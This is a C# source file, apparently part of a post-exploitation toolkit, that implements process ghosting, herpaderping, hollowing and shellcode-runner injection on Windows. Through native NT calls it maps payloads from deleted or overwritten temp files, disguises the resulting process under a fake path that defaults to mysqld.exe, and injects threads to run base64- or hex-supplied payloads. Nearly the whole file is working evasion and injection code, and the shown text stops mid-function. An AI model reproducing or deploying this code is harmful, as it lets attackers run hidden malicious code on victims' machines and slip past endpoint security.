using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

namespace Kx7Qm
{
    /// <summary>Native process injection / PE execution modes (Glutton process_ghosting /
    /// process_herpaderping / process_hollowing / scrunner / inline_scrunner equivalents):
    /// ghost, herpaderp, hollow, scrunner, inline.</summary>
    public sealed class ProcessInjectModule
    {
        // ---- shared Win32 / NT constants ----
        private const uint GENERIC_READ = 0x80000000;
        private const uint GENERIC_WRITE = 0x40000000;
        private const uint DELETE = 0x00010000;
        private const uint FILE_SHARE_ALL = 0x00000007;
        private const uint CREATE_ALWAYS = 2;
        private const uint FILE_ATTRIBUTE_NORMAL = 0x80;
        private const uint FILE_FLAG_DELETE_ON_CLOSE = 0x04000000;
        private const uint SECTION_ALL_ACCESS = 0x000F001F;
        private const uint SEC_IMAGE = 0x01000000;
        private const uint SEC_COMMIT = 0x08000000;
        private const uint PAGE_READONLY = 0x02;
        private const uint PAGE_READWRITE = 0x04;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
        private const uint THREAD_ALL_ACCESS = 0x001F03FF;
        private const uint DUPLICATE_SAME_ACCESS = 0x00000002;
        private const uint CREATE_SUSPENDED = 0x00000004;
        private const uint CREATE_NO_WINDOW = 0x08000000;
        private const uint STARTF_USESTDHANDLES = 0x00000100;
        private const uint WAIT_TIMEOUT = 0x102;
        private const uint CONTEXT_AMD64 = 0x00100000;
        private const uint CONTEXT_I386 = 0x00010000;
        private const uint CONTEXT_CONTROL = 0x00000001;
        private const uint CONTEXT_INTEGER = 0x00000002;

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr CreateFileW(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteFile(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten, IntPtr lpOverlapped);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool FlushFileBuffers(IntPtr hFile);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetFilePointerEx(IntPtr hFile, long liDistanceToMove, out long lpNewFilePointer, uint dwMoveMethod);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetEndOfFile(IntPtr hFile);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesRead);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GetThreadContext(IntPtr hThread, IntPtr lpContext);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetThreadContext(IntPtr hThread, IntPtr lpContext);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint ResumeThread(IntPtr hThread);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool DuplicateHandle(IntPtr hSourceProcessHandle, IntPtr hSourceHandle, IntPtr hTargetProcessHandle, out IntPtr lpTargetHandle, uint dwDesiredAccess, bool bInheritHandle, uint dwOptions);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern int GetProcessId(IntPtr process);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool TerminateProcess(IntPtr hProcess, uint uExitCode);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GetExitCodeProcess(IntPtr hProcess, out int lpExitCode);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint dwFreeType);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreateTimerQueueTimer(out IntPtr phNewTimer, IntPtr timerQueue, IntPtr callback, IntPtr parameter, uint dueTime, uint period, uint flags);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool DeleteTimerQueueTimer(IntPtr timerQueue, IntPtr timer, IntPtr completionEvent);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GetCurrentProcess();
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool FlushInstructionCache(IntPtr hProcess, IntPtr lpBaseAddress, UIntPtr dwSize);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr LoadLibraryA(string lpFileName);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
        [DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)]
        private static extern IntPtr GetProcAddressOrdinal(IntPtr hModule, IntPtr lpOrdinal);
        [DllImport("kernel32.dll")]
        private static extern IntPtr GetEnvironmentStringsW();
        [DllImport("kernel32.dll")]
        private static extern bool FreeEnvironmentStringsW(IntPtr lpszEnvironmentBlock);

        [DllImport("ntdll.dll")]
        private static extern int NtCreateSection(out IntPtr SectionHandle, uint DesiredAccess, IntPtr ObjectAttributes, IntPtr MaximumSize, uint SectionPageProtection, uint AllocationAttributes, IntPtr FileHandle);
        [DllImport("ntdll.dll")]
        private static extern int NtCreateProcessEx(out IntPtr ProcessHandle, uint DesiredAccess, IntPtr ObjectAttributes, IntPtr ParentProcess, uint Flags, IntPtr SectionHandle, IntPtr DebugPort, IntPtr ExceptionPort, uint JobMemberLevel);
        [DllImport("ntdll.dll")]
        private static extern int NtCreateThreadEx(out IntPtr ThreadHandle, uint DesiredAccess, IntPtr ObjectAttributes, IntPtr ProcessHandle, IntPtr StartRoutine, IntPtr Argument, uint CreateFlags, IntPtr ZeroBits, IntPtr StackSize, IntPtr MaximumStackSize, IntPtr AttributeList);
        [DllImport("ntdll.dll")]
        private static extern int NtQueryInformationProcess(IntPtr ProcessHandle, int ProcessInformationClass, IntPtr ProcessInformation, int ProcessInformationLength, out int ReturnLength);
        [DllImport("ntdll.dll")]
        private static extern int NtUnmapViewOfSection(IntPtr ProcessHandle, IntPtr BaseAddress);
        [DllImport("ntdll.dll")]
        private static extern int NtMapViewOfSection(IntPtr SectionHandle, IntPtr ProcessHandle, ref IntPtr BaseAddress, IntPtr ZeroBits, IntPtr CommitSize, IntPtr SectionOffset, ref IntPtr ViewSize, uint InheritDisposition, uint AllocationType, uint Win32Protect);
        [DllImport("ntdll.dll")]
        private static extern int RtlCreateProcessParametersEx(out IntPtr ProcessParameters, IntPtr ImagePathName, IntPtr DllPath, IntPtr CurrentDirectory, IntPtr CommandLine, IntPtr Environment, IntPtr WindowTitle, IntPtr DesktopInfo, IntPtr ShellInfo, IntPtr RuntimeData, uint Flags);
        [DllImport("ntdll.dll")]
        private static extern void RtlDestroyProcessParameters(IntPtr ProcessParameters);

        [StructLayout(LayoutKind.Sequential)]
        private struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr ExitStatus;
            public IntPtr PebBaseAddress;
            public IntPtr AffinityMask;
            public IntPtr BasePriority;
            public IntPtr UniqueProcessId;
            public IntPtr InheritedFromUniqueProcessId;
        }

        private sealed class PeInfo
        {
            public bool Is64;
            public ushort Machine;
            public uint EntryRva;
            public ulong ImageBase;
            public uint SizeOfImage;
            public uint SizeOfHeaders;
            public uint RelocRva;
            public uint RelocSize;
            public uint ImportRva;
            public uint ImportSize;
            public int LfaNew;
            public readonly List<PeSection> Sections = new List<PeSection>();
        }

        private sealed class PeSection
        {
            public uint VirtualSize;
            public uint VirtualAddress;
            public uint RawSize;
            public uint RawPtr;
        }

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "process_inject";
            o["typeName"] = "ProcessInjectModule";
            o["methods"] = new string[] { "info", "run", "execute", "ghost", "process_ghosting", "herpaderp", "process_herpaderping", "hollow", "process_hollowing", "scrunner", "inline", "inline_scrunner" };
            o["modes"] = new string[] { "ghost", "herpaderp", "hollow", "scrunner", "inline" };
            o["supported"] = Environment.OSVersion.Platform == PlatformID.Win32NT;
            o["arch"] = IntPtr.Size == 8 ? "x64" : "x86";
            return o;
        }

        public object run(IDictionary<string, object> args)
        {
            string mode = Util.StrArg(args, new string[] { "mode", "operation", "op" }, "ghost").Trim().ToLowerInvariant();
            return ExecuteMode(mode, args);
        }

        public object execute(IDictionary<string, object> args) { return run(args); }
        public object ghost(IDictionary<string, object> args) { return ExecuteMode("ghost", args); }
        public object process_ghosting(IDictionary<string, object> args) { return ExecuteMode("ghost", args); }
        public object herpaderp(IDictionary<string, object> args) { return ExecuteMode("herpaderp", args); }
        public object process_herpaderping(IDictionary<string, object> args) { return ExecuteMode("herpaderp", args); }
        public object hollow(IDictionary<string, object> args) { return ExecuteMode("hollow", args); }
        public object process_hollowing(IDictionary<string, object> args) { return ExecuteMode("hollow", args); }
        public object scrunner(IDictionary<string, object> args) { return ExecuteMode("scrunner", args); }
        public object inline(IDictionary<string, object> args) { return ExecuteMode("inline", args); }
        public object inline_scrunner(IDictionary<string, object> args) { return ExecuteMode("inline", args); }

        private static object ExecuteMode(string mode, IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                if (Environment.OSVersion.Platform != PlatformID.Win32NT)
                {
                    return Fail(o, mode, "PROCESS_INJECT_UNSUPPORTED", "process injection requires Windows");
                }
                if (mode == "ghost" || mode == "ghosting" || mode == "process_ghosting")
                    return Ghost(args, o, false);
                if (mode == "herpaderp" || mode == "herpaderping" || mode == "transacted" || mode == "process_herpaderping")
                    return Ghost(args, o, true);
                if (mode == "hollow" || mode == "hollowing" || mode == "process_hollowing")
                    return Hollow(args, o);
                if (mode == "scrunner" || mode == "sc")
                    return ScRunner(args, o);
                if (mode == "inline" || mode == "inline_scrunner")
                    return InlineSc(args, o);
                return Fail(o, mode, "PROCESS_INJECT_BAD_MODE", "unsupported mode: " + mode + " (ghost|herpaderp|hollow|scrunner|inline)");
            }
            catch (Exception ex)
            {
                return Fail(o, mode, "PROCESS_INJECT_ERROR", PostEx3Util.RootMessage(ex));
            }
        }

        private static object Fail(Dictionary<string, object> o, string mode, string code, string message)
        {
            o["success"] = false;
            o["module"] = "process_inject";
            o["mode"] = mode;
            o["code"] = code;
            o["error"] = message;
            o["message"] = message;
            return o;
        }

        private static string Quote(string s)
        {
            if (s == null) return "\"\"";
            if (s.Length > 0 && s.IndexOfAny(new char[] { ' ', '\t', '"' }) < 0) return s;
            return "\"" + s.Replace("\"", "\\\"") + "\"";
        }

        private static string Str(IDictionary<string, object> a, string[] keys, string fallback)
        {
            return Util.StrArg(a, keys, fallback);
        }

        private static bool Flag(IDictionary<string, object> a, string[] keys, bool fallback)
        {
            return Util.BoolArg(a, keys, fallback);
        }

        private static byte[] DecodeB64(string s)
        {
            string t = (s ?? "").Trim();
            if (t.Length == 0) return null;
            t = t.Replace("\r", "").Replace("\n", "").Replace(" ", "").Replace("\t", "");
            return Convert.FromBase64String(t);
        }

        private static byte[] DecodeHex(string s)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < s.Length; i++)
            {
                char c = s[i];
                if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) sb.Append(c);
            }
            string t = sb.ToString();
            if (t.Length % 2 == 1) t = t.Substring(0, t.Length - 1);
            byte[] outb = new byte[t.Length / 2];
            for (int i = 0; i < outb.Length; i++) outb[i] = Convert.ToByte(t.Substring(i * 2, 2), 16);
            return outb;
        }

        private static byte[] ReadInput(IDictionary<string, object> args, string[] b64Keys, string[] hexKeys, string[] fileKeys)
        {
            string s = Str(args, b64Keys, "").Trim();
            if (s.Length > 0)
            {
                byte[] b = DecodeB64(s);
                if (b != null && b.Length > 0) return b;
            }
            string h = Str(args, hexKeys, "").Trim();
            if (h.Length > 0)
            {
                byte[] b = DecodeHex(h);
                if (b != null && b.Length > 0) return b;
            }
            string f = Str(args, fileKeys, "").Trim();
            if (f.Length > 0 && File.Exists(f)) return File.ReadAllBytes(f);
            return null;
        }

        private static byte[] ReadPe(IDictionary<string, object> args)
        {
            return ReadInput(args,
                new string[] { "data", "peBase64", "exeBase64", "imageBase64", "targetBase64", "payloadBase64" },
                new string[] { "peHex", "dataHex", "exeHex" },
                new string[] { "peFile", "pePath", "exePath", "exeFile", "file", "path" });
        }

        private static byte[] ReadShellcode(IDictionary<string, object> args)
        {
            return ReadInput(args,
                new string[] { "data", "shellcodeBase64", "scBase64", "payloadBase64", "base64" },
                new string[] { "shellcodeHex", "scHex", "hex", "dataHex" },
                new string[] { "shellcodeFile", "file", "path" });
        }

        private static ushort U16(byte[] b, int off) { return BitConverter.ToUInt16(b, off); }
        private static uint U32(byte[] b, int off) { return BitConverter.ToUInt32(b, off); }
        private static ulong U64(byte[] b, int off) { return BitConverter.ToUInt64(b, off); }

        private static PeInfo ParsePe(byte[] data)
        {
            if (data == null || data.Length < 0x100) throw new InvalidDataException("invalid PE data: too small");
            if (data[0] != (byte)'M' || data[1] != (byte)'Z') throw new InvalidDataException("invalid PE data: missing MZ header");
            int lfanew = (int)U32(data, 0x3C);
            if (lfanew <= 0 || lfanew + 24 > data.Length) throw new InvalidDataException("invalid PE: bad e_lfanew");
            if (data[lfanew] != (byte)'P' || data[lfanew + 1] != (byte)'E' || data[lfanew + 2] != 0 || data[lfanew + 3] != 0)
                throw new InvalidDataException("invalid PE: bad PE signature");
            int fh = lfanew + 4;
            int opt = fh + 20;
            ushort machine = U16(data, fh);
            int nsec = U16(data, fh + 2);
            int optSize = U16(data, fh + 16);
            if (opt + optSize > data.Length) throw new InvalidDataException("invalid PE: optional header truncated");
            ushort magic = U16(data, opt);
            PeInfo pe = new PeInfo();
            pe.LfaNew = lfanew;
            pe.Machine = machine;
            pe.Is64 = magic == 0x20B;
            if (magic != 0x10B && magic != 0x20B) throw new InvalidDataException("invalid PE: unknown optional header magic");
            pe.EntryRva = U32(data, opt + 16);
            if (pe.Is64)
            {
                pe.ImageBase = U64(data, opt + 24);
                pe.SizeOfImage = U32(data, opt + 56);
                pe.SizeOfHeaders = U32(data, opt + 60);
                uint nrva = U32(data, opt + 108);
                int dd = opt + 112;
                if (nrva > 5 && dd + 6 * 8 <= opt + optSize)
                {
                    pe.RelocRva = U32(data, dd + 5 * 8);
                    pe.RelocSize = U32(data, dd + 5 * 8 + 4);
                }
                if (nrva > 1 && dd + 2 * 8 <= opt + optSize)
                {
                    pe.ImportRva = U32(data, dd + 1 * 8);
                    pe.ImportSize = U32(data, dd + 1 * 8 + 4);
                }
            }
            else
            {
                pe.ImageBase = U32(data, opt + 28);
                pe.SizeOfImage = U32(data, opt + 56);
                pe.SizeOfHeaders = U32(data, opt + 60);
                uint nrva = U32(data, opt + 92);
                int dd = opt + 96;
                if (nrva > 5 && dd + 6 * 8 <= opt + optSize)
                {
                    pe.RelocRva = U32(data, dd + 5 * 8);
                    pe.RelocSize = U32(data, dd + 5 * 8 + 4);
                }
                if (nrva > 1 && dd + 2 * 8 <= opt + optSize)
                {
                    pe.ImportRva = U32(data, dd + 1 * 8);
                    pe.ImportSize = U32(data, dd + 1 * 8 + 4);
                }
            }
            if (pe.SizeOfImage == 0 || pe.SizeOfImage > 0x20000000) throw new InvalidDataException("invalid PE: bad SizeOfImage");
            int secOff = opt + optSize;
            for (int i = 0; i < nsec; i++)
            {
                int so = secOff + i * 40;
                if (so + 40 > data.Length) break;
                PeSection s = new PeSection();
                s.VirtualSize = U32(data, so + 8);
                s.VirtualAddress = U32(data, so + 12);
                s.RawSize = U32(data, so + 16);
                s.RawPtr = U32(data, so + 20);
                pe.Sections.Add(s);
            }
            if (IntPtr.Size == 8 && machine != 0x8664)
                throw new InvalidDataException("PE architecture mismatch: payload is x86 but current process is x64");
            if (IntPtr.Size == 4 && machine != 0x14C)
                throw new InvalidDataException("PE architecture mismatch: payload is x64 but current process is x86");
            return pe;
        }

        private static byte[] BuildImage(byte[] data, PeInfo pe, ulong remoteBase)
        {
            byte[] image = new byte[pe.SizeOfImage];
            int hdr = (int)Math.Min((ulong)pe.SizeOfHeaders, (ulong)data.Length);
            if (hdr > image.Length) hdr = image.Length;
            Buffer.BlockCopy(data, 0, image, 0, hdr);
            for (int i = 0; i < pe.Sections.Count; i++)
            {
                PeSection s = pe.Sections[i];
                if (s.RawSize == 0 || s.RawPtr >= data.Length) continue;
                int copy = (int)Math.Min(s.RawSize, (uint)(data.Length - (int)s.RawPtr));
                if (copy <= 0) continue;
                if (s.VirtualAddress >= image.Length) continue;
                if (s.VirtualAddress + copy > image.Length) copy = image.Length - (int)s.VirtualAddress;
                Buffer.BlockCopy(data, (int)s.RawPtr, image, (int)s.VirtualAddress, copy);
            }
            long delta = (long)remoteBase - (long)pe.ImageBase;
            if (delta != 0)
            {
                if (pe.RelocRva == 0 || pe.RelocSize == 0)
                    throw new InvalidOperationException("image base " + remoteBase.ToString("x") + " differs from preferred base and no relocation table");
                int pos = (int)pe.RelocRva;
                int end = (int)Math.Min((ulong)pe.RelocRva + pe.RelocSize, (ulong)image.Length);
                while (pos + 8 <= end)
                {
                    uint pageRva = U32(image, pos);
                    uint blockSize = U32(image, pos + 4);
                    if (blockSize < 8) break;
                    int entry = pos + 8;
                    int blockEnd = (int)Math.Min((ulong)(pos + blockSize), (ulong)end);
                    while (entry + 2 <= blockEnd)
                    {
                        ushort val = U16(image, entry);
                        int type = val >> 12;
                        int off = val & 0x0FFF;
                        int at = (int)pageRva + off;
                        if (type == 3 && at + 4 <= image.Length)
                        {
                            uint v = U32(image, at);
                            v = (uint)((long)v + delta);
                            Buffer.BlockCopy(BitConverter.GetBytes(v), 0, image, at, 4);
                        }
                        else if (type == 10 && at + 8 <= image.Length)
                        {
                            ulong v = U64(image, at);
                            v = (ulong)((long)v + delta);
                            Buffer.BlockCopy(BitConverter.GetBytes(v), 0, image, at, 8);
                        }
                        entry += 2;
                    }
                    pos += (int)blockSize;
                }
            }
            return image;
        }

        private static void DrainPipeAsync(IntPtr hRead, out Thread pump, out MemoryStream ms)
        {
            MemoryStream localMs = new MemoryStream();
            ms = localMs;
            Thread t = new Thread(delegate()
            {
                try
                {
                    FileStream fs = new FileStream(hRead, FileAccess.Read, true);
                    try
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                        {
                            lock (localMs) { localMs.Write(buf, 0, n); }
                        }
                    }
                    finally { fs.Close(); }
                }
                catch (Exception) { }
            });
            t.IsBackground = true;
            t.Start();
            pump = t;
        }

        private static byte[] FinishProcess(IntPtr hProcess, IntPtr hThread, IntPtr hRead, Thread pump, MemoryStream ms, int timeoutMs, bool wait, bool capture, out bool timedOut, out int exitCode)
        {
            timedOut = false;
            exitCode = -1;
            if (!wait)
            {
                if (pump != null) pump.Join(100);
                byte[] partial = new byte[0];
                if (ms != null) lock (ms) { partial = ms.ToArray(); }
                return partial;
            }
            uint wr = WaitForSingleObject(hProcess, timeoutMs > 0 ? (uint)timeoutMs : 120000u);
            if (wr == WAIT_TIMEOUT)
            {
                timedOut = true;
                try { TerminateProcess(hProcess, 1); } catch (Exception) { }
                WaitForSingleObject(hProcess, 1000);
            }
            if (pump != null) pump.Join(1500);
            int code;
            if (GetExitCodeProcess(hProcess, out code)) exitCode = code;
            byte[] output = new byte[0];
            if (ms != null) lock (ms) { output = ms.ToArray(); }
            return output;
        }

        private static void CloseQuiet(IntPtr h)
        {
            if (h != IntPtr.Zero && h.ToInt64() != -1) { try { CloseHandle(h); } catch (Exception) { } }
        }

        // ================= Process Ghosting / Herpaderping =================
        private static object Ghost(IDictionary<string, object> args, Dictionary<string, object> o, bool herpaderp)
        {
            string mode = herpaderp ? "herpaderp" : "ghost";
            byte[] data = ReadPe(args);
            if (data == null || data.Length == 0) return Fail(o, mode, "PROCESS_INJECT_NO_DATA", "data (base64) is required");
            PeInfo pe = ParsePe(data);
            string fakePath = Str(args, new string[] { "fakePath", "imagePath", "host", "excuteFile" }, @"C:\Program Files\MySQL\MySQL Server 8.0\mysqld.exe");
            string startupArgs = Str(args, new string[] { "startupArgs", "args", "arguments", "commandLine" }, "");
            bool wait = Flag(args, new string[] { "wait" }, true);
            bool capture = Flag(args, new string[] { "captureOutput", "capture" }, true);
            int timeoutMs = (int)Util.LongArg(args, new string[] { "timeout", "timeoutMs", "readWaitTime", "waitMs" }, 120000);
            if (timeoutMs <= 0) timeoutMs = 120000;
            if (timeoutMs > 600000) timeoutMs = 600000;

            IntPtr hFile = IntPtr.Zero;
            IntPtr hSection = IntPtr.Zero;
            IntPtr hProcess = IntPtr.Zero;
            IntPtr hThread = IntPtr.Zero;
            IntPtr hRead = IntPtr.Zero, hWrite = IntPtr.Zero, hRemoteWrite = IntPtr.Zero;
            string tempPath = "";
            try
            {
                // 1. stage PE into a temp file (delete-on-close for ghosting)
                string[] dirs = new string[] { Path.GetTempPath(), @"C:\Windows\Temp", @"C:\Users\Public" };
                string lastErr = "";
                uint share = FILE_SHARE_ALL;
                uint flags = FILE_ATTRIBUTE_NORMAL | (herpaderp ? 0u : FILE_FLAG_DELETE_ON_CLOSE);
                uint access = GENERIC_READ | GENERIC_WRITE | (herpaderp ? 0u : DELETE);
                for (int i = 0; i < dirs.Length && hFile == IntPtr.Zero; i++)
                {
                    string dir = dirs[i];
                    if (dir == null || dir.Length == 0) continue;
                    if (!Directory.Exists(dir)) continue;
                    string p = Path.Combine(dir, (herpaderp ? "h_" : "g_") + Guid.NewGuid().ToString("N") + (herpaderp ? ".dat" : ".tmp"));
                    IntPtr f = CreateFileW(p, access, share, IntPtr.Zero, CREATE_ALWAYS, flags, IntPtr.Zero);
                    if (f == IntPtr.Zero || f.ToInt64() == -1)
                    {
                        lastErr = p + " err=" + Marshal.GetLastWin32Error();
                        continue;
                    }
                    hFile = f;
                    tempPath = p;
                }
                if (hFile == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_TEMP", "CreateFileW failed for temp file (all candidate dirs): " + lastErr);
                uint written;
                if (!WriteFile(hFile, data, (uint)data.Length, out written, IntPtr.Zero) || written != data.Length)
                    return Fail(o, mode, "PROCESS_INJECT_WRITE", "WriteFile failed errcode:" + Marshal.GetLastWin32Error());
                FlushFileBuffers(hFile);

                // 2. image section -> process
                int st = NtCreateSection(out hSection, SECTION_ALL_ACCESS, IntPtr.Zero, IntPtr.Zero, PAGE_READONLY, SEC_IMAGE, hFile);
                if (st != 0) return Fail(o, mode, "PROCESS_INJECT_SECTION", "NtCreateSection(SEC_IMAGE) failed status=0x" + st.ToString("x"));
                if (!herpaderp) { CloseHandle(hFile); hFile = IntPtr.Zero; } // delete-on-close drops the directory entry
                st = NtCreateProcessEx(out hProcess, PROCESS_ALL_ACCESS, IntPtr.Zero, GetCurrentProcess(), 0, hSection, IntPtr.Zero, IntPtr.Zero, 0);
                if (st != 0 || hProcess == IntPtr.Zero) return Fail(o, mode, "PROCESS_INJECT_PROCESS", "NtCreateProcessEx failed status=0x" + st.ToString("x"));
                CloseQuiet(hSection); hSection = IntPtr.Zero;

                if (herpaderp)
                {
                    // Overwrite the staged file with benign bytes before the process starts.
                    FlushFileBuffers(hFile);
                    long newPos;
                    SetFilePointerEx(hFile, 0, out newPos, 0);
                    byte[] junk = new byte[Math.Min(data.Length, 4096)];
                    Random rnd = new Random();
                    rnd.NextBytes(junk);
                    junk[0] = (byte)'M'; junk[1] = (byte)'Z';
                    uint jw;
                    WriteFile(hFile, junk, (uint)junk.Length, out jw, IntPtr.Zero);
                    if (data.Length > junk.Length)
                    {
                        SetFilePointerEx(hFile, junk.Length, out newPos, 0);
                        SetEndOfFile(hFile);
                    }
                    FlushFileBuffers(hFile);
                    CloseHandle(hFile); hFile = IntPtr.Zero;
                }

                // 3. optional stdout pipe + inherit handle in target
                if (capture)
                {
                    if (Win32.CreateInheritablePipe(out hRead, out hWrite))
                    {
                        if (!DuplicateHandle(GetCurrentProcess(), hWrite, hProcess, out hRemoteWrite, 0, false, DUPLICATE_SAME_ACCESS))
                        {
                            CloseQuiet(hRead); CloseQuiet(hWrite);
                            hRead = IntPtr.Zero; hWrite = IntPtr.Zero; hRemoteWrite = IntPtr.Zero;
                            capture = false;
                        }
                    }
                    else capture = false;
                }

                // 4. process parameters (image path, command line, std handles)
                string cmdline = Quote(fakePath) + (startupArgs.Length > 0 ? " " + startupArgs : "");
                string pErr = WriteProcessParams(hProcess, fakePath, cmdline, capture ? hRemoteWrite : IntPtr.Zero);
                if (pErr.Length > 0) return Fail(o, mode, "PROCESS_INJECT_PARAMS", pErr);

                // 5. resolve imports against the target address space, then start at entry (or stub)
                IntPtr remoteBase = ReadPebImageBase(hProcess);
                if (remoteBase == IntPtr.Zero) remoteBase = new IntPtr((long)pe.ImageBase);
                ResolveImports(hProcess, (ulong)remoteBase.ToInt64(), data, pe);
                IntPtr entry = new IntPtr(remoteBase.ToInt64() + (long)pe.EntryRva);
                IntPtr startRoutine = entry;
                if (capture && hRemoteWrite != IntPtr.Zero)
                {
                    IntPtr stub = BuildRemoteStartupStub(hProcess, hRemoteWrite, entry);
                    if (stub != IntPtr.Zero) startRoutine = stub;
                }
                if (hRemoteWrite != IntPtr.Zero) { CloseQuiet(hRemoteWrite); hRemoteWrite = IntPtr.Zero; }
                st = NtCreateThreadEx(out hThread, THREAD_ALL_ACCESS, IntPtr.Zero, hProcess, startRoutine, IntPtr.Zero, 0, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
                if (st != 0 || hThread == IntPtr.Zero)
                {
                    uint tid;
                    hThread = CreateRemoteThread(hProcess, IntPtr.Zero, UIntPtr.Zero, startRoutine, IntPtr.Zero, 0, out tid);
                    if (hThread == IntPtr.Zero)
                        return Fail(o, mode, "PROCESS_INJECT_THREAD", "NtCreateThreadEx failed status=0x" + st.ToString("x") + " err=" + Marshal.GetLastWin32Error());
                }
                if (hWrite != IntPtr.Zero) { CloseQuiet(hWrite); hWrite = IntPtr.Zero; }
                int pid = GetProcessId(hProcess);
                Thread pump = null; MemoryStream ms = null;
                if (capture && hRead != IntPtr.Zero) DrainPipeAsync(hRead, out pump, out ms);
                bool timedOut; int exitCode;
                byte[] output = FinishProcess(hProcess, hThread, hRead, pump, ms, timeoutMs, wait, capture, out timedOut, out exitCode);
                string text = Util.DecodeAuto(output);
                o["success"] = true;
                o["module"] = "process_inject";
                o["mode"] = mode;
                o["operation"] = mode;
                o["pid"] = pid;
                o["peSize"] = data.Length;
                o["imageBase"] = "0x" + remoteBase.ToInt64().ToString("x");
                o["entryPoint"] = "0x" + entry.ToInt64().ToString("x");
                o["wait"] = wait;
                o["timedOut"] = timedOut;
                o["exitCode"] = exitCode;
                o["output"] = text;
                if (output != null) o["outputBase64"] = Convert.ToBase64String(output);
                if (herpaderp) o["stagedFile"] = tempPath;
                return o;
            }
            finally
            {
                CloseQuiet(hRemoteWrite);
                CloseQuiet(hFile);
                CloseQuiet(hSection);
                CloseQuiet(hWrite);
                CloseQuiet(hRead);
                CloseQuiet(hThread);
                CloseQuiet(hProcess);
            }
        }

        private static string ReadCString(byte[] data, int offset)
        {
            if (offset < 0 || offset >= data.Length) return null;
            int i = offset;
            while (i < data.Length && data[i] != 0) i++;
            if (i == offset) return null;
            return Encoding.ASCII.GetString(data, offset, i - offset);
        }

        private static int RvaToFileOffset(byte[] data, PeInfo pe, uint rva)
        {
            if (rva < pe.SizeOfHeaders && rva < data.Length) return (int)rva;
            for (int i = 0; i < pe.Sections.Count; i++)
            {
                PeSection s = pe.Sections[i];
                uint size = Math.Max(s.RawSize, s.VirtualSize);
                if (rva >= s.VirtualAddress && rva < s.VirtualAddress + size)
                {
                    int off = (int)s.RawPtr + (int)(rva - s.VirtualAddress);
                    if (off >= 0 && off < data.Length) return off;
                }
            }
            return -1;
        }

        private static IntPtr ReadPebImageBase(IntPtr hProcess)
        {
            PROCESS_BASIC_INFORMATION pbi = GetPbi(hProcess);
            if (pbi.PebBaseAddress == IntPtr.Zero) return IntPtr.Zero;
            int ibOff = IntPtr.Size == 8 ? 0x10 : 0x08;
            byte[] b = new byte[IntPtr.Size];
            IntPtr nr;
